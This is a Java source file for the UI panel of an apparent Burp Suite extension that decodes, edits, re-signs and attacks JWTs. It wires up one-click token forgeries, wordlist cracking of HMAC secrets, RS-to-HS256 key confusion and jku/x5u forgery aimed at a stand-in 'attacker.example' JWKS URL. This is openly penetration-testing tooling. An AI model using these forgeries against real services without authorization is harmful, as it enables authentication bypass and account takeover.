package io.github.begdebekir.burp.jwtforge;

import burp.api.montoya.MontoyaApi;
import io.github.begdebekir.burp.common.MiniJson;
import io.github.begdebekir.burp.common.Text;
import io.github.begdebekir.burp.common.Ui;

import javax.swing.*;
import javax.swing.event.DocumentEvent;
import javax.swing.event.DocumentListener;
import java.awt.*;
import java.time.Instant;
import java.util.List;
import java.util.Map;

/** Token workbench: decode, edit, re-sign, crack and attack a JWT. */
public class JwtPanel extends JPanel {
    private final MontoyaApi api;
    private final JTextArea header;
    private final JTextArea payload;
    private final JTextField signature = new JTextField();
    private final JTextArea result;
    private final JLabel claims = new JLabel(" ");
    private final JLabel status = new JLabel(" ");
    private final JComboBox<Jwt.Attack> attacks = new JComboBox<>();
    private final JTextField secret = new JTextField("secret", 18);
    private final JComboBox<String> hsAlg = new JComboBox<>(new String[]{"HS256", "HS384", "HS512"});
    private final JTextArea publicKey;
    private final JTextField jkuUrl = new JTextField("https://attacker.example/jwks.json", 28);
    private final JComboBox<String> jkuHeader = new JComboBox<>(new String[]{"jku", "x5u"});
    private final JTextArea jwks;
    private Jwt original;
    private boolean updating;
    private Runnable onChange = () -> {};

    public JwtPanel(MontoyaApi api, boolean editable) {
        super(new BorderLayout(6, 6));
        this.api = api;
        Font mono = Ui.mono(api);
        header = Ui.area(6, "", mono);
        payload = Ui.area(12, "", mono);
        result = Ui.area(3, "", mono);
        result.setLineWrap(true);
        result.setEditable(!editable);
        publicKey = Ui.area(6, "-----BEGIN PUBLIC KEY-----\n...\n-----END PUBLIC KEY-----", mono);
        jwks = Ui.area(8, "", mono);
        jwks.setEditable(false);
        signature.setFont(mono);
        attacks.setRenderer(new DefaultListCellRenderer() {
            @Override
            public Component getListCellRendererComponent(JList<?> l, Object v, int i, boolean s, boolean f) {
                putClientProperty("html.disable", Boolean.TRUE);
                super.getListCellRendererComponent(l, v, i, s, f);
                if (v instanceof Jwt.Attack a) setText(a.name());
                return this;
            }
        });

        DocumentListener dl = new DocumentListener() {
            public void insertUpdate(DocumentEvent e) { rebuild(); }
            public void removeUpdate(DocumentEvent e) { rebuild(); }
            public void changedUpdate(DocumentEvent e) { rebuild(); }
        };
        header.getDocument().addDocumentListener(dl);
        payload.getDocument().addDocumentListener(dl);
        signature.getDocument().addDocumentListener(dl);
        if (!editable) {
            result.getDocument().addDocumentListener(new DocumentListener() {
                public void insertUpdate(DocumentEvent e) { pasted(); }
                public void removeUpdate(DocumentEvent e) { pasted(); }
                public void changedUpdate(DocumentEvent e) { pasted(); }
            });
        }

        JPanel left = new JPanel(new BorderLayout(4, 4));
        JSplitPane hp = new JSplitPane(JSplitPane.VERTICAL_SPLIT,
                Ui.titled("Header", Ui.scroll(header)), Ui.titled("Payload", Ui.scroll(payload)));
        hp.setResizeWeight(0.3);
        left.add(hp, BorderLayout.CENTER);
        left.add(Ui.stack(Ui.field("Signature: ", signature), claims), BorderLayout.SOUTH);

        JTabbedPane tools = new JTabbedPane();
        tools.addTab("Attacks", Ui.stack(
                new JLabel("<html>One-click forgeries. Apply, then send the request (Repeater/Intruder) and compare the response.</html>"),
                Ui.row(attacks, Ui.button("Apply", e -> applyAttack())),
                Ui.row(Ui.button("Restore original", e -> setToken(original == null ? "" : original.raw)),
                        Ui.button("exp +10 years", e -> bumpExp()),
                        Ui.button("Copy token", e -> copy()))));
        tools.addTab("Sign / Crack", Ui.stack(
                Ui.row(new JLabel("Secret:"), secret, hsAlg, Ui.button("Sign", e -> sign())),
                Ui.row(Ui.button("Crack (built-in list)", e -> crack(Jwt.WEAK_SECRETS)),
                        Ui.button("Crack (wordlist file)…", e -> {
                            List<String> words = Ui.loadWordlist(this);
                            if (words != null) crack(words);
                        }))));
        tools.addTab("Key confusion", Ui.stack(
                new JLabel("<html>Paste the server's RSA/EC public key (PEM, e.g. from /jwks.json or the TLS cert).</html>"),
                Ui.scroll(publicKey),
                Ui.row(Ui.button("Generate RS→HS256 tokens", e -> confusion()))));
        tools.addTab("jku / x5u", Ui.stack(
                Ui.row(jkuHeader, jkuUrl, Ui.button("Forge", e -> jkuForge())),
                new JLabel("Host this JWKS at the URL above (e.g. Collaborator, exploit server):"),
                Ui.scroll(jwks)));

        JPanel right = new JPanel(new BorderLayout(4, 4));
        right.add(tools, BorderLayout.NORTH);
        right.add(Ui.titled(editable ? "Resulting token (written into the request)" : "Token (paste here)", Ui.scroll(result)), BorderLayout.CENTER);
        right.add(status, BorderLayout.SOUTH);

        JSplitPane main = new JSplitPane(JSplitPane.HORIZONTAL_SPLIT, left, right);
        main.setResizeWeight(0.5);
        add(main, BorderLayout.CENTER);
    }

    public void onChange(Runnable r) {
        this.onChange = r;
    }

    public void setToken(String token) {
        Jwt j = Jwt.parse(token);
        if (j == null) {
            status.setText("Not a valid JWT");
            return;
        }
        if (original == null) original = j;
        updating = true;
        header.setText(MiniJson.prettyOrRaw(j.headerJson));
        payload.setText(MiniJson.prettyOrRaw(j.payloadJson));
        signature.setText(j.signatureB64);
        result.setText(j.raw);
        updating = false;
        header.setCaretPosition(0);
        payload.setCaretPosition(0);
        refreshAttacks(j);
        describe(j);
        onChange.run();
    }

    /** Resets the "original" so Restore and isModified track this new token. */
    public void load(String token) {
        original = Jwt.parse(token);
        setToken(token);
    }

    public String token() {
        return result.getText().trim();
    }

    public boolean isModified() {
        return original != null && !original.raw.equals(token());
    }

    private void pasted() {
        if (updating) return;
        String t = result.getText().trim();
        Jwt j = Jwt.parse(t);
        if (j != null && (original == null || !t.equals(original.raw))) {
            SwingUtilities.invokeLater(() -> load(t));
        }
    }

    private void rebuild() {
        if (updating) return;
        updating = true;
        try {
            String t = Jwt.unsigned(header.getText(), payload.getText()) + "." + signature.getText().trim();
            result.setText(t);
            Jwt j = Jwt.parse(t);
            if (j != null) describe(j);
        } finally {
            updating = false;
        }
        onChange.run();
    }

    private void refreshAttacks(Jwt j) {
        attacks.removeAllItems();
        for (Jwt.Attack a : j.automaticAttacks()) attacks.addItem(a);
    }

    private void describe(Jwt j) {
        Map<String, Object> p = j.payload();
        StringBuilder sb = new StringBuilder("<html>alg <b>").append(Text.html(Text.truncate(String.valueOf(j.alg()), 40))).append("</b>");
        for (String k : new String[]{"exp", "iat", "nbf"}) {
            Object v = p.get(k);
            if (v instanceof Number n) {
                Instant t = Instant.ofEpochSecond(n.longValue());
                sb.append(" &nbsp; ").append(k).append(" ").append(t);
                if (k.equals("exp") && t.isBefore(Instant.now())) sb.append(" <font color='red'>(expired)</font>");
            }
        }
        if (!p.containsKey("exp")) sb.append(" &nbsp; <font color='#d08000'>no exp claim</font>");
        claims.setText(sb.append("</html>").toString());
    }

    private void applyAttack() {
        Jwt.Attack a = (Jwt.Attack) attacks.getSelectedItem();
        if (a == null) return;
        Jwt.Attack keep = a;
        setTokenKeepOriginal(a.token());
        status.setText(keep.description());
    }

    private void setTokenKeepOriginal(String token) {
        Jwt orig = original;
        setToken(token);
        original = orig;
        if (orig != null) refreshAttacks(orig);
        onChange.run();
    }

    private Jwt current() {
        return Jwt.parse(token());
    }

    private void bumpExp() {
        Jwt c = current();
        if (c == null) return;
        long exp = Instant.now().getEpochSecond() + 10L * 365 * 24 * 3600;
        String p = Jwt.withHeader(c.payloadJson, "exp", exp);
        updating = true;
        payload.setText(MiniJson.prettyOrRaw(p));
        updating = false;
        rebuild();
        status.setText("exp set to " + Instant.ofEpochSecond(exp) + " (signature unchanged: re-sign if you know the key)");
    }

    private void sign() {
        Jwt c = current();
        String hj = c != null ? c.headerJson : Jwt.compactJson(header.getText());
        String pj = c != null ? c.payloadJson : Jwt.compactJson(payload.getText());
        String alg = (String) hsAlg.getSelectedItem();
        setTokenKeepOriginal(Jwt.signHmac(alg, secret.getText(), hj, pj));
        status.setText("Signed with " + alg + " and the given secret.");
    }

    private void crack(List<String> words) {
        Jwt target = original != null ? original : current();
        if (target == null || !target.alg().toUpperCase().startsWith("HS")) {
            status.setText("Cracking needs an HS256/384/512 token.");
            return;
        }
        status.setText("Cracking with " + words.size() + " candidates…");
        new SwingWorker<String, Void>() {
            @Override
            protected String doInBackground() {
                String s = target.crack(words);
                return s != null ? s : target.crack(target.contextSecrets(null));
            }

            @Override
            protected void done() {
                try {
                    String s = get();
                    if (s == null) {
                        status.setText("Secret not found in " + words.size() + " candidates.");
                    } else {
                        secret.setText(s);
                        status.setText("<html><font color='red'><b>SECRET FOUND: '" + Text.html(s) + "'</b></font> — use Sign to forge tokens.</html>");
                        api.logging().logToOutput("JWT Forge: secret for token " + target.raw.substring(0, Math.min(30, target.raw.length())) + "… is '" + s + "'");
                    }
                } catch (Exception ex) {
                    status.setText("Cracking failed: " + ex.getMessage());
                }
            }
        }.execute();
    }

    private void confusion() {
        Jwt c = original != null ? original : current();
        if (c == null) return;
        List<Jwt.Attack> list = c.keyConfusion(publicKey.getText());
        if (list.isEmpty()) {
            status.setText("Paste a public key first.");
            return;
        }
        for (Jwt.Attack a : list) attacks.addItem(a);
        attacks.setSelectedItem(list.get(0));
        applyAttack();
        status.setText("Added " + list.size() + " key-confusion tokens to the Attacks list (first one applied).");
    }

    private void jkuForge() {
        Jwt c = original != null ? original : current();
        if (c == null) return;
        Jwt.Attack a = c.jku(jkuUrl.getText().trim(), (String) jkuHeader.getSelectedItem());
        jwks.setText(Jwt.jwks("arsenal-jku"));
        setTokenKeepOriginal(a.token());
        status.setText(a.description());
    }

    private void copy() {
        Toolkit.getDefaultToolkit().getSystemClipboard().setContents(new java.awt.datatransfer.StringSelection(token()), null);
        status.setText("Token copied.");
    }
}
